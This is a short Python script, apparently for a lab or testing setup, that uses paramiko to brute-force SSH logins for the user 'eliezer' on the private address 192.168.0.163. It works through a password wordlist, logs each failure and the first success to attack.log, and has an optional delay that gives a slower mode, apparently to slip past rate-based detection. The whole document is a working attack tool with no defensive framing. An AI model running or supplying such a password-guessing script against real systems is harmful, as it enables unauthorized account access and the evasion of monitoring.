import paramiko, time, sys, datetime

target = "192.168.0.163"
user = "eliezer"
interval = float(sys.argv[1]) if len(sys.argv) > 1 else 0  # 0=modo rápido, >0=modo lento
passwords = [line.strip() for line in open("wordlist.txt")]

log = open("attack.log", "a")
for pwd in passwords:
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(target, username=user, password=pwd, timeout=3)
        log.write(f"{datetime.datetime.now()} SUCCESS {user}:{pwd}\n")
        log.flush()
        client.close()
        break
    except paramiko.AuthenticationException:
        log.write(f"{datetime.datetime.now()} FAIL {user}:{pwd}\n")
        log.flush()
    except Exception as e:
        log.write(f"{datetime.datetime.now()} ERROR {e}\n")
    finally:
        client.close()
    if interval > 0:
        time.sleep(interval)
